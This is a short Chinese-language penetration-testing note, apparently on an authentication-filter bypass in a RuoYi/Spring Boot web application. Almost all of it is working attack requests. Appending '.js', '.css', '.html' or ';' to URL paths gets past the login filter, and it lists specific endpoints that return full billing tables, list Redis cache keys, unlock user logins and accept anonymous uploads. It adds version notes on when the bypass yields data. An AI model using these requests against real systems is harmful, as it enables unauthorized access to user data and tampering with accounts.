## 判据
- 对照组：`GET /system/user/1` → 401「认证失败，无法访问系统资源」
- 绕过组：`GET /system/user/1.js` → 200 `{"code":500,"msg":"请求参数类型不匹配，参数[userId]要求类型为：'java.lang.Long'，但输入值为：'1.js'"}`
- `;` 组：`GET /api/v1/userBilling/page;?pageNum=1&pageSize=1` → 200 全表数据

## 可绕过后缀
`.js` `.css` `.html`（仅这三个；`.png .ico .map .txt .svg .json .xml .jsx` 均 401）

## `;` 绕过（推荐，路由干净）
```
GET /api/v1/userBilling/page;?pageNum=1&pageSize=100
GET /api/v1/ai/queryModels;
PUT /ai/canvasTool/saveAll;   (Content-Type: application/json, body=CanvasImageToolConfigVo 数组)
POST /api/v1/temp/uploadImage;  {"sessionId":"x","image":"data:image/png;base64,..."}
```
注意：`;` 只绕过全局过滤器；控制器内部的 `SecurityUtils.getUserId()` 二次校验仍会拦住写面（返回 500「请先登录」或 SQL `user_id` 为空）。能匿名用的只有 @SaIgnore / 无二次校验的端点。

## `.js` 绕过（适合 String 型 path variable）
```
GET /system/config/configKey/<key>.js        → 200 code:200（key 被污染为 <key>.js）
GET /tool/gen/download/<tableName>.js        → 进入 genTableService.download，EL1007E 回显
GET /monitor/cache/getKeys/<cacheName>.js    → bate 可匿名列 Redis keys
GET /monitor/logininfor/unlock/<userName>.js → bate 匿名 200（写操作）
```
数字型变量（userId/ossId/roleId）会被 `.js` 污染成 `1.js` → 类型校验失败，无法取数。Spring Boot 2.x（suffixPatternMatch 生效）会剥后缀，此时可直接取数；3.x 不会。

## 已知不存在
`/tool/gen/createTable`（RuoYi 经典任意 SQL 执行点）在 1.1.8/1.4.0 已移除，POST 返回 `Request method 'POST' not supported`。